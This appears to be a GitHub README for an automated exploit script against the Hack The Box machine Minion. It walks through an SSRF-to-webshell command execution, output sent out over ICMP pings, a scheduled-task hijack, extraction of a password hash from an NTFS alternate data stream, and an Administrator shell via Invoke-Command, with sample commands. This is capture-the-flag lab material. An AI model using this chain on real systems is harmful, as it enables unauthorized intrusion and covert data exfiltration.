# HTB: Minion — Auto-Pwn

> ⚠️ **For authorized penetration testing and CTF use only. See [Disclaimer](#disclaimer) below.**

Automated exploitation script for **Hack The Box: Minion** (Insane / Windows). Handles the full chain from initial RCE to Administrator shell — entirely over ICMP, because the box firewall blocks all outbound TCP/UDP.

Reference writeup: [0xdf — HTB: Minion](https://0xdf.gitlab.io/2022/04/07/htb-minion.html)

## Pwn Image

<img width="1027" height="1337" alt="image" src="https://github.com/user-attachments/assets/cdb4eb06-6cf0-4886-8b12-41fc3f24ba54" />
<img width="1048" height="1094" alt="image" src="https://github.com/user-attachments/assets/0aacef75-23f9-42a4-b81b-2448aadd9675" />

---

## - Something to point out, claude made the desgins in the script, it also fixed a couple of issues. All in all, it's a really good machine.

---

## Why This Box Is Hard

Minion exposes a single port: **IIS on TCP 62696**. A hidden `/backend` path leads to an SSRF via `test.asp`, which proxies requests to an internal `cmd.aspx` webshell. You have blind RCE — but the firewall silently drops all outbound TCP and UDP. The **only** way to get data back is over **ICMP (ping)**. This script implements a full interactive shell using PowerShell's `Ping.Send()` and Scapy to sniff the returning pings.

```
Attacker                        Minion (10.10.10.57)
   │                                   │
   │  GET /test.asp?u=http://127.0.0.1/cmd.aspx?xcmd=...  │
   │ ────────────────────────────────► │
   │                                   │  cmd.aspx executes PowerShell
   │                                   │  PowerShell encodes output
   │  ◄─────── ICMP ping floods ───────│  sends back over pings
   │  (Scapy sniffs Raw payload)       │
```

---

## Requirements

```bash
pip install scapy requests
```

- Python 3.x
- `scapy` — for sniffing ICMP responses
- `requests` — for sending HTTP requests
- **Must run with `sudo`** — Scapy requires raw socket access to sniff ICMP packets at the network level. Without root, the sniffer silently captures nothing and all commands time out.
- Network access to the target on port `62696`
- `cmd.aspx` webshell already present at `http://127.0.0.1:80/cmd.aspx` on the target (pre-existing on the box)

---

## Usage

```bash
sudo python3 minion_pwn.py <VICTIM_IP> <YOUR_TUN0_IP>
```

**Example:**

```bash
sudo python3 minion_pwn.py 10.129.6.23 10.10.14.159
```

> Your IP must be your `tun0` (HTB VPN) address, not your LAN address.  
> The script sniffs on the `tun0` interface by default.

---

## What It Does

The script runs three automated steps, then drops into an interactive admin shell.

### Step 1 — User Flag (Scheduled Task Hijack)

`C:\sysadmscripts\c.ps1` is writable by the current user (`defaultapppool`). A scheduled task runs it periodically as a higher-privileged user (`decoder`).

The script overwrites `c.ps1` with a command that copies decoder's Desktop to `C:\programdata\`, then polls `log.txt` every 30 seconds to detect when the task fires (up to ~6 minutes).

```
c.ps1 overwritten → scheduled task fires → decoder's desktop copied
→ user.txt read back over ICMP
```

### Step 2 — Password Extraction (NTFS Alternate Data Stream)

decoder's Desktop contains `backup.zip`. The Administrator's password hash is stored in an **NTFS Alternate Data Stream** on the zip file (`backup.zip:pass`), invisible to normal directory listings.

The script extracts it with:
```powershell
Get-Content C:\programdata\backup.zip -Stream pass
```

The hash `28a5d1e0c15af9f8fce7db65d75bbf17` is pre-cracked to `1234test`. For an unknown hash, the script prompts you to enter the cracked value (use [CrackStation](https://crackstation.net)).

### Step 3 — Root Flag (Invoke-Command as Administrator)

With the Administrator password, commands are run via `Invoke-Command` with a PSCredential object:

```powershell
$cred = New-Object PSCredential('minion\administrator', $secpass)
Invoke-Command -ComputerName localhost -Credential $cred -ScriptBlock { ... }
```

`root.exe` on the Administrator's Desktop prints the root flag when executed.

---

## Interactive Shell

After the automated steps, the script drops into a persistent interactive shell running as `minion\administrator`, with output returned over ICMP:

```
minion(admin)> whoami
minion\administrator

minion(admin)> type C:\users\administrator\desktop\root.txt
<flag>

minion(admin)> exit
```

---

## Architecture

| Component         | Description                                              |
|-------------------|----------------------------------------------------------|
| `_fire()`         | Sends base64-encoded PowerShell via SSRF → cmd.aspx      |
| `_icmp_wrapper()` | Wraps PS output to send back as ICMP ping payloads       |
| `_admin_wrapper()`| Wraps commands in `Invoke-Command` with PSCredential     |
| `run()`           | Execute as `defaultapppool`, collect ICMP output         |
| `run_admin()`     | Execute as `Administrator`, collect ICMP output          |
| `AdminShell`      | `cmd.Cmd`-based interactive shell using `run_admin()`    |
| ICMP sniffer      | Scapy daemon thread sniffs `Raw` payload from ping floods |

---

## Troubleshooting

| Symptom                          | Fix                                                              |
|----------------------------------|------------------------------------------------------------------|
| No ICMP response on any command  | Check you ran with `sudo`; verify `tun0` is correct interface   |
| `whoami` returns empty           | Wrong `MY_IP` — must match tun0, not LAN                        |
| Step 1 times out                 | Scheduled task may run every 5 min — wait the full 6 min        |
| ADS stream empty                 | Extract the zip manually then re-run the `Get-Content` step     |
| Admin commands hang              | Wrong password — confirm hash was cracked correctly             |

---

## Disclaimer

**This tool is provided for educational purposes and authorized security testing only.**

The author(s) accept **no responsibility or liability** for any damage, unauthorized access, data loss, or legal consequences resulting from the use or misuse of this tool. This includes use against any system without explicit written permission from the system owner.

Unauthorized use may violate:
- **Computer Fraud and Abuse Act (CFAA)** — United States
- **Computer Misuse Act 1990** — United Kingdom
- Cybercrime legislation applicable in your jurisdiction

**You are solely responsible for ensuring your use of this tool complies with all applicable laws and regulations.**

> *Use only on systems you own or have been explicitly authorized to test — including HTB machines only while your active session is running.*
